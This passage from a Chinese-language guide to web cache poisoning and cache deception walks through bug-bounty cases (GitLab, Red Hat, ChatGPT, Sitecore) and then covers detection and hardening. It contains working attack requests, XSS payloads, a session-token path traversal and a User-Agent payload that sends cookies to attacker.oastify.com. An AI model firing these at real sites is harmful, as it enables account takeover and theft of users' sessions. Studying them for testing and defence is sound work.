私有项目常把 `/assets/main.js` 之类共享 JS 托管在 21 个子域上。若 `X-Forwarded-Host` 影响这些资产的重定向逻辑却不参与键控，被缓存的响应就会变成指向攻击者 JS 的 301，从而在所有导入该资产的站点形成存储型 XSS。

```http
GET /assets/main.js HTTP/1.1
Host: target.com
X-Forwarded-Host: attacker.com
```

梳理哪些主机复用同一资产路径，即可证明多子域沦陷。[15]

## 6.5 GitLab 静态资源 DoS（`X-HTTP-Method-Override`）

**来源**：[HackerOne report #1160407 — Cache poisoning Denial of Service](https://hackerone.com/reports/1160407)

GitLab 从 Google Cloud Storage 提供静态 bundle，而 GCS 遵从 `X-HTTP-Method-Override`。把 `GET` 覆盖为 `HEAD` 会返回可缓存的 `200 OK` 与 `Content-Length: 0`，边缘缓存生成键时又忽略 HTTP 方法：

```http
GET /static/app.js HTTP/1.1
Host: gitlab.com
X-HTTP-Method-Override: HEAD
```

一次请求便把所有 `GET` 的 JS bundle 换成空响应体，实际使 UI 瘫痪。应针对静态资产测试方法覆盖（`X-HTTP-Method-Override`、`X-Method-Override` 等），并确认缓存是否随方法变化。[15][27]

## 6.6 HackerOne 静态资产循环（`X-Forwarded-Scheme`）

**来源**：二手汇编（[15]），原报告号未给出。

Rails 的 Rack 中间件信任 `X-Forwarded-Scheme` 决定是否强制 HTTPS。对 `/static/logo.png` 伪造 `http` 会触发可缓存的 301，使所有用户此后拿到重定向（或循环）而非资源：

```http
GET /static/logo.png HTTP/1.1
Host: hackerone.com
X-Forwarded-Scheme: http
```

条件允许时把 scheme 伪造与 host 伪造组合，可为高可见度资源构造难以恢复的重定向。[15]

## 6.7 Cloudflare Host 头大小写错配

**来源**：二手汇编（[15]），原报告号未给出。

Cloudflare 为缓存键归一化 `Host` 头，却把原始大小写转发给源站。发送 `Host: TaRgEt.CoM` 会在源站路由/模板中触发不同行为，同时仍填充规范小写缓存桶：

```http
GET / HTTP/1.1
Host: TaRgEt.CoM
```

通过重放混合大小写 Host（及其他被归一化的头）、对比缓存响应与源站响应来枚举 CDN 租户，可发现共享平台上的缓存投毒。[15]

## 6.8 Red Hat Open Graph 元数据投毒

**来源**：[Practical Web Cache Poisoning — James Kettle](https://portswigger.net/research/practical-web-cache-poisoning)

把 `X-Forwarded-Host` 注入 Open Graph 标签，可把反射型 HTML 注入升级为存储型 XSS——一旦 CDN 缓存该页即生效。测试时使用无害缓存破坏参数，避免伤害生产用户：

```http
GET /en?dontpoisoneveryone=1 HTTP/1.1
Host: www.redhat.com
X-Forwarded-Host: a."?><script>alert(1)</script>
```

社交媒体抓取器会消费被缓存的 Open Graph 标签，因此单个被投毒条目会把 payload 分发到远超直接访客的范围。[15][24]

## 6.9 OpenAI ChatGPT：通配缓存规则 + 路径遍历取会话 token

**来源**：[ChatGPT Account Takeover - Wildcard Web Cache Deception](https://nokline.github.io/bugbounty/2024/02/04/ChatGPT-ATO.html)（[4]）

> 说明：原文对同一 OpenAI/Cloudflare 案例分两节叙述（CDN 通配缓存、路径遍历窃取**认证会话 token**），此处合并为一节。

这是 **Web Cache Deception**（缓存欺骗），不是投毒：受害者的敏感响应被写入公共缓存，攻击者再匿名取回。[4]

### 6.9.1 发现过程：通配缓存规则

ChatGPT 的「分享」功能允许用户把对话以 `/share/` 路径公开分享。测试中发现：

- 继续对话后，分享链接的内容不更新，是缓存行为的症状；
- 响应头出现 `CF-Cache-Status: HIT`（Cloudflare 命中）；
- 请求不存在的 `/share/random-path-that-does-not-exist` 同样被缓存。

由此判断 Cloudflare 存在一条通配缓存规则 `/share/*`：任何以 `/share/` 开头的路径都会按 CDN 规则缓存，无论内容类型、无论扩展名。

### 6.9.2 攻击链：URL 编码路径遍历

关键不一致是请求经两次 URL 解析——CDN 一次、源站一次：

| 层 | 对 `%2F..%2F` 的处理 | 结果 |
|----|----------------------|------|
| Cloudflare CDN | 不解码、不规范化 | 视为普通字符串 → 匹配 `/share/*` → 缓存 |
| 源站 Web 服务器 | 解码 `%2F`→`/`、规范化 `..` | 实际路由到 `/api/auth/session` |

payload：

```text
https://chat.openai.com/share/%2F..%2Fapi/auth/session?cachebuster=123
```

### 6.9.3 分步拆解

1. **受害者访问恶意链接**（社工投递）：

    ```http
    GET /share/%2F..%2Fapi/auth/session?cachebuster=123 HTTP/1.1
    Host: chat.openai.com
    Cookie: <受害者的认证 Cookie>
    ```

2. **CDN 处理**：路径以 `/share/` 开头 → 匹配 `/share/*`；不解码 `%2F`、不规范化 `..`；回源并缓存响应，缓存键为 `/share/%2F..%2Fapi/auth/session?cachebuster=123`。
3. **源站处理**：解码并规范化后实际路径为 `/api/auth/session`；请求携带受害者认证 Cookie，源站返回包含其**认证会话 token** 的 JSON，响应被 CDN 缓存。
4. **攻击者取回**：攻击者请求同一 URL → 缓存命中 → 拿到受害者的认证会话 token → 可直接冒用该会话完成**账户接管**（读取对话、账单等账户数据）。

### 6.9.4 为什么是 Wildcard

普通缓存欺骗需要追加 `.css`/`.js` 等静态扩展名，而 `/share/*` 规则完全不检查扩展名：只要路径以 `/share/` 开头就缓存。配合路径遍历，可逃逸到服务器上的任意端点，使任意敏感 API（如 `/api/auth/session`、`/api/user/profile`）都可能被写入公共缓存。

### 6.9.5 关键要点

- 通配缓存规则（`/share/*`）比扩展名规则（`*.css`）危险得多，不需要静态扩展名伪装。
- CDN 与源站对 URL 的解析分歧是欺骗的核心：CDN 认为资源在 `/share/` 下（可缓存），源站实际处理的是敏感端点（`/api/auth/session`）。
- `cachebuster=123` 用于把缓存写入攻击者可控、易识别的键，避免与正常访问者的共享条目混淆。
- 此处依赖的缓存与源站解析差异与 [0x04](#0x04-分隔符规范化与静态资源差异) 一致。

## 6.10 Sitecore 预认证 HTML 缓存投毒（不安全的 XAML Ajax 反射）

**来源**：[Cache Me If You Can (Sitecore Experience Platform Cache Poisoning to RCE)](https://labs.watchtowr.com/cache-me-if-you-can-sitecore-experience-platform-cache-poisoning-to-rce/)（[10]）

Sitecore 特有的模式可通过预认证 XAML 处理器与 AjaxScriptManager 反射，在未认证情况下写入 HtmlCache。当请求到达 `Sitecore.Shell.Xaml.WebControl` 处理器时，会有一个 `xmlcontrol:GlobalHeader`（派生自 `Sitecore.Web.UI.WebControl`）可用，且允许如下反射调用：

```http
POST /-/xaml/Sitecore.Shell.Xaml.WebControl
Content-Type: application/x-www-form-urlencoded

__PARAMETERS=AddToCache("key","<html>…payload…</html>")&__SOURCE=ctl00_ctl00_ctl05_ctl03&__ISEVENT=1
```

这会在攻击者选定的缓存键下写入任意 HTML，一旦得知缓存键即可精确投毒。[10] 缓存键构造、ItemService 枚举以及后续认证后的反序列化 RCE，见 [Sitecore](../../CMS,%20SaaS%20%26%20Managed%20Platforms/Sitecore/README.md)。

该漏洞为 **CVE-2025-53693**（WT-2025-0023），影响 **Sitecore Experience Platform 10.4.1 rev. 011628**；补丁于 **2025-06/07** 发布。[10]

## 6.11 头反射 XSS + 并行请求播种（Cache Seeding，User-Agent，自动缓存 .js）

**来源**：[How I found a 0-Click Account takeover in a public BBP and leveraged it to access Admin-Level functionalities](https://hesar101.github.io/posts/How-I-found-a-0-Click-Account-takeover-in-a-public-BBP-and-leveraged-It-to-access-Admin-Level-functionalities/)（[8]）

发现起点是一次 `GET /` 响应里出现了 `WhatsApp/2.23.20.0`——这是用户在 WhatsApp 内打开链接时设置的 UA，作者由此怀疑响应来自缓存。但 CDN 响应头显示内容直接来自源站而非 CDN 缓存，且 CDN 会自动剥离缓存相关响应头；数小时后再次请求同一页面，响应内容已经变化，这才确认页面确实来自某层缓存。进一步排查后，投毒实际发生在公司基础设施内部的缓存层，而非 CDN 本身（原文："an internal caching layer within the company's infrastructure—not the CDN itself"）；蓝队处置时也是直接禁用了内部缓存层（原文："the internal cache layer is disabled"）。

该真实模式把基于头的反射原语与 CDN/WAF 行为串联，稳定地把反射 XSS 播种到其他人会命中的缓存键下。[8] 需区分两个层次：投毒落点是公司内部的缓存层；CDN 只是使能条件——它剥离缓存相关响应头、隐藏缓存状态，并自动缓存 `.js`（即使未显式开启），WAF 则把标记为恶意的流量分流到不同的内部处理流。威胁模型有三个前提：

1. 主页把不可信请求头（如 `User-Agent`）反射进可执行上下文，且该头不参与页面缓存键的常规维度。
2. 公司内部缓存层存在并对页面响应做缓存；CDN 剥离 `Cache-Control` 等缓存相关响应头，并自动缓存以 `.js` 结尾的请求（即使未显式开启缓存），而 WAF 不检查 `.js` GET 的请求内容，但仍执行限流与基于 IP 信誉的封禁。
3. CDN 对外的响应隐藏缓存头（不显示 `X-Cache`、`CF-Cache-Status`），投毒效果往往只在数小时的刷新周期后显现。

### 6.11.1 攻击机制

两个请求都携带同一个恶意 `User-Agent`（用 Burp Match & Replace 全局替换），以单包并发同时发送：

```http
# 请求 1 — .js 路径（CDN 自动缓存 .js）
GET /script.js HTTP/1.1
Host: target.com
User-Agent: Mo00ozilla/5.0</script><script>new Image().src='https://attacker.oastify.com?a='+document.cookie</script>"

# 请求 2 — / 路径（内部缓存层缓存主页）
GET / HTTP/1.1
Host: target.com
User-Agent: Mo00ozilla/5.0</script><script>new Image().src='https://attacker.oastify.com?a='+document.cookie</script>"
```

竞争结果：`.js` 不反射 UA，请求 1 正常返回 JS；请求 2 到达主页，源站把 UA 反射进 HTML，响应含 XSS。随后请求 `/script.js` 的缓存命中返回的却是主页 HTML，而不是 JS。原文作者没有确认原因，只写道：原文 "How exactly? I still don't know. My current assumption is that it may be a race condition in the way the WAF handles requests."（究竟如何发生他也不知道，只猜测是 WAF 处理请求的竞态）。**推断**：原文作者未确认原因，仅猜测是 WAF 处理请求的竞态；「请求 2 的主页 HTML 被写进请求 1 的 `.js` 缓存槽」这一缓存槽交叉，是本文基于可观测行为（单包并发后 `/script.js` 返回主页 HTML）给出的合理假设，而非已证实的机制。

```mermaid
sequenceDiagram
    actor A as 攻击者
    participant CW as 缓存层/WAF
    participant O as 源站 Origin
    participant V as 正常用户

    Note over A: Burp Match & Replace<br/>全局替换 UA
    A->>CW: 请求1 GET /script.js 携带恶意 UA
    A->>CW: 请求2 GET / 携带恶意 UA
    Note over CW: 单包并发到达

    CW->>O: 请求1 回源
    O-->>CW: 正常 JS 内容，.js 不反射 UA
    CW->>O: 请求2 回源
    Note over O: 主页反射 UA，产生 XSS
    O-->>CW: 主页 HTML，含反射的恶意 UA

    Note over CW: 推断：疑似竞态/WAF 处理差异<br/>导致 .js 缓存槽被主页 HTML 覆盖（原文未证实）
    Note over CW: .js 缓存条目<br/>内容为含 XSS 的主页 HTML

    V->>CW: GET /script.js
    CW-->>V: 缓存命中，返回含 XSS 的主页 HTML
    Note over V: 浏览器以 HTML 上下文执行，XSS 触发
```

### 6.11.2 为什么其他访客会受影响

`.js` 静态资源的缓存键通常不包含 `User-Agent`（CDN 一般不为静态文件配置 `Vary: User-Agent`），因此无论受害者用什么浏览器、什么 UA，请求 `/script.js` 都会命中同一份被投毒的缓存。这在 `.js` 场景下对应的就是「所有请求 `/script.js` 的访客」——该缓存键不含 UA 维度；只有目标 CDN 对静态资源声明了 `Vary: User-Agent` 时，才只有同 UA 的访客命中。上面的 UA 即用于窃取非 HttpOnly cookie 的 payload，`document.cookie` 会被外带到攻击者服务器。缓存层为何发生交叉覆盖的确切内部机制未公开，原文作者也只猜测是 WAF 处理请求的竞态；因此上文「`.js` 缓存槽被主页 HTML 覆盖」属于基于可观测行为（主页反射 UA、CDN 自动缓存 `.js`、单包并发后 `/script.js` 返回主页 HTML）的推断，而非已证实的内部路径。

### 6.11.3 实战步骤与限制

1. 先确认反射来源：主页会把自定义 `User-Agent` 反射进响应。关键前提是该效果只在请求由 HTML 页面自身发起时出现，直接经 Burp Repeater 触发不生效（原文："this only happened if the request came from the HTML itself—not when I triggered it through Burp Repeater"）。作者用浏览器扩展实现，也可用 Burp 的 Match & Replace 给同源请求统一加头。[9]
2. 了解 WAF 行为：WAF 不检查 `.js` GET 的请求内容，但仍执行限流与基于 IP 信誉的封禁。第一个恶意 payload 发出后该 IP 就会被标记为恶意，后续抓取缓存需要更换干净 IP。
3. 使用干净 IP，通过 Match & Replace 设置恶意 `User-Agent`；在 Burp Repeater 中用「Send group in parallel」（单包模式效果最好）准备两个请求：先对同源 `.js` 资源路径发起 `GET`，紧接着 `GET` 主页 `/`。作者在新 VPN 出口上成功，切回曾用于投毒的旧 IP 则失败。
4. 多视点验证：许多 CDN 隐藏缓存头，效果可能数小时后才出现；使用多个出口 IP、错开时间窗口，并限速以免触发限流或信誉标记。使用 CDN 自身云内的 IP 有时能提高路由一致性。
5. 若存在严格 CSP，payload 需在主页 HTML 上下文执行且 CSP 允许内联或被上下文绕过才有效。

UA payload 以常见浏览器前缀 `Mozilla/5.0` 作为前导可提高命中率；实际命中仍取决于目标是否把 `User-Agent` 纳入 `Vary`。

影响：若会话 cookie 不是 `HttpOnly`，可批量窃取所有被投毒 HTML 用户的 `document.cookie`，实现零点击账户接管。

## 6.12 产品级缺陷案例速查

| 案例 | 向量 | 影响 | 详节 |
|------|------|------|------|
| CVE-2021-27577（Apache Traffic Server） | URL fragment 未剥离，缓存键不含 `#` 后 payload，后端仍处理 | 缓存投毒（XSS / 开放重定向） | [7.1](#71-apache-traffic-servercve-2021-27577) |
| Cloudflare 403 缓存 | 错误 `Authorization` 访问 S3/Azure 返回 403，被 Cloudflare 缓存 | 信息泄露 / 可用性 | [7.2](#72-403-与对象存储) |
| Akamai 非法头字符 | RFC 9110 `tchar` 范围外字符（如 `\`）触发 400 且被缓存 | CPDoS | [7.5](#75-非法头字段) |
| User-Agent 规则反噬 | 封禁 FFUF/Nuclei UA 的规则使封禁响应被缓存 | 缓存投毒 / DoS | [7.4](#74-user-agent-规则) |

---

# 0x07 产品级与实现缺陷实例

## 7.1 Apache Traffic Server（CVE-2021-27577）

ATS 会转发 URL 中的 fragment 而不剥离，且缓存键只用 host、path、query（忽略 fragment）。因此 `/#/../?r=javascript:alert(1)` 会原样发给后端，而缓存键中不含 payload，只有 host、path、query。[5] CVE 条目见 [CVE-2021-27577](https://www.cve.org/CVERecord?id=CVE-2021-27577)。

受影响版本：ATS **7.0.0–7.1.12、8.0.0–8.1.1、9.0.0–9.0.1**（CVE-2021-27577）。该技巧要求 ATS 后面的代理把 `#` 编码为 `%23`；若后端还会规范化 `/../`，可进一步重定向到任意路径，升级为 XSS / 开放重定向。[5]

## 7.2 403 与对象存储

Cloudflare 在 **2021-08-03 之前**会缓存 403 响应，即使没有 `Cache-Control` 指令：用错误 `Authorization` 头访问 S3 或 Azure Storage Blob 会得到 403，而该 403 被缓存（Exodus 的 `downloads.exodus.com` 案例获 $2,500）。Cloudflare 之后已改为默认不缓存 403；其他代理是否仍如此需自行验证。[5]

## 7.3 注入键控参数

缓存常把特定 GET 参数纳入缓存键。例如 Fastly 的 Varnish 会缓存 `size` 参数；但若同时发送该参数的 URL 编码形式（如 `siz%65`）并附带错误值，缓存键仍按正确的 `size` 构造，后端却处理编码形式里的值。对第二个 `size` 参数做 URL 编码，使其被缓存忽略、被后端采用；把该参数设为 0 就得到一个可缓存的 400 Bad Request。[5]

示例：

```text
GET /?size=100&siz%65=0
```

- 缓存键 = `size=100`
- 后端把 `siz%65` 解码为 `size=0` → 返回 400，且被缓存 → DoS

条件：Fastly（Varnish）在生成缓存键前**不做 URL 规范化**；同时发送两个 `size` 参数时二者都进入键，但后端取**最后一个**；把第二个 `size` URL 编码后，缓存忽略它而源站仍使用它。[5]

## 7.4 User-Agent 规则

有些开发者封禁 FFUF、Nuclei 等高流量工具的 User-Agent 以减轻负载。讽刺的是，这种做法的封禁响应本身可能被缓存，反而引入缓存投毒与 DoS。[5]

## 7.5 非法头字段

HTTP 字段名使用 `token` 语法；包含语法外字符的头本应被拒绝，但中间件与源站并不总是一致解析。已披露的 Akamai 行为会转发非法头名，并在缺少 `Cache-Control` 时缓存由此产生的 `400`；因此一个含 `\` 之类非法字符的头就可能制造可缓存的错误。[5][17]

## 7.6 寻找新头

用 **Google BigQuery 查询 HTTP Archive** 中 `Vary` 响应头的取值，得到被缓存键控的头名；再与 **Param Miner 的内置头列表**合并，共约 2,900 行。清单见 [headers.txt](https://gist.github.com/iustin24/92a5ba76ee436c85716f003dda8eecc6)。[5]

## 7.7 Fastly Host 头注入与缓存键坐标

某目标的 Fastly Varnish 配置对地图图片路径**只把坐标**（如 `/4/151/16`）纳入缓存键，其余 URL 组件被忽略。Fastly 会拒绝不在白名单中的 `Host`，但请求里再附带一个 `Fastly-host` 头（值为白名单域名）即可绕过；这样可以把 `redacted-cdn.com` 上的 DOM XSS 页面缓存到 `assets.redacted.com` 的键下，实现跨源 XSS。[5]

---

# 0x08 缓存欺骗

## 8.1 原理与测试路径

缓存欺骗的目标是让客户端**加载会被缓存保存、却含其敏感信息**的资源。[14]

首先，`.css`、`.js`、`.png` 等**扩展名**通常被配置为**存入缓存**。因此访问 `www.example.com/profile.php/nonexistent.js` 时，缓存很可能因看到 `.js` 扩展名而存储响应；而若应用实际返回的是 `www.example.com/profile.php` 中的**敏感用户内容**，攻击者即可从其他用户那里窃取这些内容。

其他值得测试的路径：

- `www.example.com/profile.php/.js`
- `www.example.com/profile.php/.css`
- `www.example.com/profile.php/test.js`
- `www.example.com/profile.php/../test.js`
- `www.example.com/profile.php/%2e%2e/test.js`
- `www.example.com/profile.php;admin.js`（`;` 作为分隔符，源站忽略其后的后缀）
- 使用较少见的扩展名，如 `.avif`、`.webp`、`.woff2`——CDN 可能与安全策略覆盖不一致。bxmbn 用 `.avif` 绕过 Cloudflare **Cache Deception Armor**（案例 #1391635）[6]。

静态目录、点段与静态文件（`/robots.txt`、`/favicon.ico`、`/index.html`）的缓存欺骗变体见 [4.4 静态资源判定](#44-静态资源判定)。

一个更清晰的例子见 HackerOne 报告 #593712：[HackerOne report #593712](https://hackerone.com/reports/593712)。[3] 其中说明：加载不存在的 `http://www.example.com/home.php/non-existent.css` 时，会返回 `http://www.example.com/home.php`（**含用户敏感信息**）的内容，并被缓存服务器保存；随后攻击者在自己的浏览器访问同一 URL，即可观察先前用户访问留下的**机密信息**。[3]

这要求**缓存代理按文件扩展名（`.css`）而非内容类型缓存**；该例中 `home.php/non-existent.css` 的 Content-Type 是 `text/html` 而非 `text/css`。[3]

测试时给每个请求不同的缓存键（cache buster），并尽量用代理/Repeater 取回缓存响应，不要在浏览器里直接验证，以免应用重定向或清空本地状态掩盖问题。[14]

利用 HTTP 请求走私实施缓存欺骗的方法，见 [HTTP Request Smuggling](../HTTP%20Request%20Smuggling/README.md)。

## 8.2 压缩依赖的认证响应泄漏（RubyGems，历史模型）

对比认证端点在**带/不带 `Accept-Encoding: gzip`** 时的缓存头；不要仅凭未压缩请求就推断安全。RubyGems 旧版 legacy API-key 登录流程中，gzip 压缩响应先经 `Rack::Deflater` 再经 `Rack::ETag`：后者无法检查压缩体，只发出 `Cache-Control: no-cache`，**丢失了 `private`**，响应也缺少 `Vary: Authorization`。Fastly 随后在某一边缘节点把含 key 的成功响应共享长达一小时，即使调用方未认证。不带 gzip 的普通 `curl` 会收到 `Cache-Control: private, must-revalidate`，因而错过该问题。[21]

触发客户端为 **RubyGems < 3.2.0**，走 `GET /api/v1/api_key`；`Rack::Deflater` 于 **2016-10-10** 引入。[21]

授权测试时，对比同一端点在两种编码下的状态码、`Cache-Control`、`Vary` 与缓存命中头，再确认在一个测试账号下取得的响应能否在同一边缘节点、不带其授权的情况下被重放。裸 `no-cache` 指令不等价于 `private`，缓存行为必须在 CDN 处验证。

> **该 RubyGems 问题已于 2026-07 修复并吊销旧 key**，因此它是一个寻找同类「压缩/中间件缓存头错配」的**历史模型**，而非当前可用的 RubyGems 漏洞。[21]

## 8.3 CSPT 辅助的认证缓存投毒（账户接管）

该模式把单页应用（SPA）中的客户端路径遍历（CSPT）原语与基于扩展名的 CDN 缓存结合，把原本只能通过认证 API 调用获取的敏感 JSON 公开缓存。

高层思路：

- 敏感 API 端点要求自定义认证头，源站也正确标记为不可缓存；
- 追加一个静态外观后缀（如 `.css`）使 CDN 把该路径当作静态资产缓存，且通常不按敏感头变化；
- SPA 存在 CSPT：把用户可控的路径片段拼进 API URL，同时附带受害者认证头（如 `X-Auth-Token`）；注入 `../..` 遍历后，认证请求被重定向到可缓存路径变体（`…/v1/token.css`），CDN 便把受害者的 token JSON 缓存到公开键下；
- 之后任何人都可在无认证情况下 `GET` 同一缓存键，取回受害者的 token。[11][12][13]

示例（合成数据）：

- 敏感端点（源站不可缓存）：

```http
GET /v1/token HTTP/1.1
Host: api.example.com
X-Auth-Token: <REDACTED>
Accept: application/json

HTTP/1.1 200 OK
Content-Type: application/json
Cache-Control: no-cache, no-store, must-revalidate
X-Cache: Miss from cdn

{"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9..."}
```

- 静态外观后缀让 CDN 转为可缓存：

```http
GET /v1/token.css HTTP/1.1
Host: api.example.com
X-Auth-Token: <REDACTED>
Accept: application/json

HTTP/1.1 200 OK
Content-Type: application/json
Cache-Control: max-age=86400, public
X-Cache: Hit from cdn

{"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9..."}
```

- SPA 中的 CSPT 附带认证头并允许遍历：

```js
const urlParams = new URLSearchParams(window.location.search);
const userId = urlParams.get('userId');

const apiUrl = `https://api.example.com/v1/users/info/${userId}`;

fetch(apiUrl, {
  method: 'GET',
  headers: { 'X-Auth-Token': authToken }
});
```

- 利用链：
  1. 诱导受害者访问一个向 SPA 路径参数注入点段的 URL，例如 `https://example.com/user?userId=../../../v1/token.css`；
  2. SPA 发出认证 fetch 到 `https://api.example.com/v1/users/info/../../../v1/token.css`；
  3. 浏览器规范化后解析为 `https://api.example.com/v1/token.css`；
  4. CDN 把 `.css` 当作静态资产，按 `Cache-Control: public, max-age=...` 缓存该 JSON；
  5. 公开取回：任何人对 `https://api.example.com/v1/token.css` 发 `GET` 即可获得缓存的 token JSON。

前置条件：

- SPA 对同一 API 源（或跨源且 CORS 可用）执行认证 fetch/XHR 并附带敏感头或 bearer token；
- 边缘/CDN 对静态外观路径（如 `*.css`、`*.js`、图片）应用基于扩展名的缓存，且缓存键不随敏感头变化；
- 基础端点的源站不可缓存（正确），但扩展名后缀变体未被边缘规则阻止。

验证清单：

- 找出敏感动态端点，尝试 `.css`、`.js`、`.jpg`、`.json` 等后缀，在内容仍为 JSON 时观察 `Cache-Control: public/max-age` 与 `X-Cache: Hit`（或等价物，如 `CF-Cache-Status`）。
- 定位把用户可控输入拼进 API 路径、同时附带认证头的客户端代码，注入 `../` 序列把认证请求重定向到目标端点。
- 用代理或服务端日志确认重定向后的请求带有认证头，且 CDN 在遍历后的路径下缓存了响应。
- 从全新上下文（无认证）请求同一路径，确认秘密 JSON 从缓存返回。

## 8.4 认证 HTML 条目 + 查询缓存破坏参数

并非所有缓存欺骗都需要路径混淆或静态扩展名。一种常见变体是：**认证 HTML 响应 + 可共享缓存 + 攻击者可控缓存键 + 响应体中的用户专属秘密**。[16]

典型指标：

- 认证页面首次加载返回 **`X-Cache: MISS`**，重放时返回 **`X-Cache: HIT`**；
- **`Cache-Control`** 允许共享缓存（如缺少 **`private`** / **`no-store`**）；
- HTML 源码包含**受害者专属数据**，如 JWT、CSRF token、邮箱、账户设置，或内联 JavaScript 中的会话引导对象。

最小验证流程：

1. 认证后请求一个本应因人而异的页面（若首页引导会话状态，也仍值得关注）。
2. 在 Burp Repeater 中重放完全相同的请求。
3. 对比 **`X-Cache`**、**`Age`**、**`Cache-Control`**。
4. 检查缓存响应体而非只看头：若秘密嵌入 HTML/JS，命中同一缓存键的另一用户就可能拿到它们。

若大量用户不断覆盖共享条目，可加入**攻击者选定的查询参数**隔离缓存键：

```http
GET /?cacheBuster=1 HTTP/1.1
Host: target.com
Cookie: session=<victim-session>
```

若缓存按完整 URL 建键，诱导受害者访问该确切 URL 就会把其认证响应存到可预测条目，攻击者随后可匿名请求。这对「全局可缓存、却仍向 DOM 注入每用户状态」的首页尤其有用。

## 8.5 SameSite=Lax 的投递约束

当受害者必须从攻击者控制的站点播种缓存时，要记住：默认的 **`SameSite=Lax` cookie 通常不会随跨站子资源请求（如 `<img>`、`<script>`、XHR/fetch）发送**。[16] 因此如下 payload 往往只用**未认证**响应填充缓存：

```html
<img src="https://target.com/?cacheBuster=1">
```

要用受害者的认证 HTML 播种缓存，应改用**顶级导航**原语，因为 `SameSite=Lax` 仍允许 cookie 随链接、许多 `GET` 重定向等跨站导航发送：

```html
<meta http-equiv="refresh" content="0; url=https://target.com/?cacheBuster=1">
<p>If not redirected, <a href="https://target.com/?cacheBuster=1">open target</a>.</p>
```

实操清单：

- 先确认**子资源**版本**不**携带 cookie；
- 再切换到**顶级导航**，验证可缓存响应现在包含仅属受害者的数据；
- 从干净上下文重新请求该确切的 cache-buster URL，确认秘密从缓存返回。

只要被缓存的 HTML 暴露了可复用的会话材料，这就能把噪声大、随机性强的缓存欺骗变成**定向账户接管原语**。

---

# 0x09 防御与工具

## 9.1 检测

- 系统化对比响应头：`X-Cache`、`Age`、`Cache-Control`、`Cache-Status`、`CF-Cache-Status`，判断命中与缓存寿命。
- 用 [Param Miner](https://portswigger.net/bappstore/17d2949a985c4b7ca092728dba871943) 枚举可能改变响应的参数与头；用不同浏览器/UA 复测投毒是否生效。[1]
- 对错误响应做缓存探测，但记住状态码可能不被缓存而漏报；DoS 验证遵循小爆炸半径流程（5.1）。
- 对比认证与匿名缓存键，模糊测试 `Content-Type` 等少被键控的头，探测暴露的缓存维护动词（6.2）。

## 9.2 加固

- 不要让非键输入影响响应内容；确需影响时，把它纳入缓存键或 `Vary`。[1]
- 让缓存与源站解析一致：不要只在一侧规范化（[U1] 的防御是「**不要规范化缓存键**」，也**不要把分隔符后的后缀转发给源站**）；确保 `Cache-Control` 的 `no-store`/`private` 优先于缓存规则。[U1]
- 把按扩展名/静态目录的缓存规则限定在真正的静态内容上，避免动态端点经后缀变体被缓存（8.1）。
- 避免缓存错误响应；对 HMO，限制或禁用 `X-HTTP-Method-Override` 等方法覆盖头；对 `PURGE`、`TRACE` 等缓存维护/调试动词做访问控制或禁用（6.2、6.5）。
- 对非法头/畸形请求，可返回缓存不保存的错误码（多数缓存不缓存 5xx），避免可缓存的 4xx 被用于 CPDoS；具体以目标缓存策略实测为准。
- 及时修补存在缓存投毒缺陷的代理/框架版本（如 ATS CVE-2021-27577、Next.js 相关公告）。

## 9.3 工具

- [Param Miner](https://portswigger.net/bappstore/17d2949a985c4b7ca092728dba871943)：枚举可影响响应的参数与头。
- [Web Cache Vulnerability Scanner](https://github.com/Hackmanit/Web-Cache-Vulnerability-Scanner)：自动测试缓存投毒，支持多种技术且高度可配置。示例用法：`wcvs -u example.com`。
- [toxicache](https://github.com/xhzeem/toxicache)：Golang 扫描器，在 URL 列表中查找缓存投毒并测试多种注入技术。
- [CacheDecepHound（cdhound）](https://github.com/g4nkd/cdhound)：Python 扫描器，检测 Web 服务器的缓存欺骗漏洞。

---

## 参考资料

- [1] PortSwigger: Web cache poisoning — [Web cache poisoning](https://portswigger.net/web-security/web-cache-poisoning)
- [2] PortSwigger: Exploiting cache design flaws – cookie-handling vulnerabilities — [Exploiting cache design flaws](https://portswigger.net/web-security/web-cache-poisoning/exploiting-design-flaws#using-web-cache-poisoning-to-exploit-cookie-handling-vulnerabilities)
- [3] HackerOne report #593712 – Web Cache Deception — [HackerOne report #593712](https://hackerone.com/reports/593712)
- [4] ChatGPT Account Takeover - Wildcard Web Cache Deception — [ChatGPT Account Takeover - Wildcard Web Cache Deception](https://nokline.github.io/bugbounty/2024/02/04/ChatGPT-ATO.html)
- [5] Cache Poisoning at Scale — [Cache Poisoning at Scale](https://youst.in/research/cache-poisoning-at-scale/)
- [6] How I Test For Web Cache Vulnerabilities + Tips And Tricks — [How I Test For Web Cache Vulnerabilities + Tips And Tricks](https://bxmbn.medium.com/how-i-test-for-web-cache-vulnerabilities-tips-and-tricks-9b138da08ff9)
- [7] How I Hacked All Zendesk Sites (265,000+ sites) with one line — [How I Hacked All Zendesk Sites 265,000 Site By One Line](https://www.linkedin.com/pulse/how-i-hacked-all-zendesk-sites-265000-site-one-line-abdalhfaz/)
- [8] How I found a 0-Click Account takeover in a public BBP… — [How I found a 0-Click Account takeover in a public BBP and leveraged it to access Admin-Level functionalities](https://hesar101.github.io/posts/How-I-found-a-0-Click-Account-takeover-in-a-public-BBP-and-leveraged-It-to-access-Admin-Level-functionalities/)
- [9] Burp Proxy Match & Replace — [Match and replace rules](https://portswigger.net/burp/documentation/desktop/tools/proxy/match-and-replace)
- [10] watchTowr Labs – Sitecore XP cache poisoning → RCE — [Cache Me If You Can (Sitecore Experience Platform Cache Poisoning to RCE)](https://labs.watchtowr.com/cache-me-if-you-can-sitecore-experience-platform-cache-poisoning-to-rce/)
- [11] Cache Deception + CSPT: Turning Non Impactful Findings into Account Takeover — [Cache Deception + CSPT: Turning Non Impactful Findings into Account Takeover](https://zere.es/posts/cache-deception-cspt-account-takeover/)
- [12] Bypassing WAFs to Exploit CSPT Using Encoding Levels — [Bypassing WAFs to Exploit CSPT Using Encoding Levels](https://matanber.com/blog/cspt-levels)
- [13] Exploiting Client-Side Path Traversal: CSRF Is Dead, Long Live CSRF — Maxence Schmitt (OWASP Foundation) — [YouTube](https://www.youtube.com/watch?v=O1ZN_OCfNzg)
- [14] PortSwigger: Web Cache Deception — [Web cache deception](https://portswigger.net/web-security/web-cache-deception)
- [15] Cache Poisoning Case Studies Part 1: Foundational Attacks Behind a $100K+ Vulnerability Class — [Cache Poisoning Case Studies Part 1](https://herish.me/blog/cache-poisoning-case-studies-part-1-foundational-attacks/)
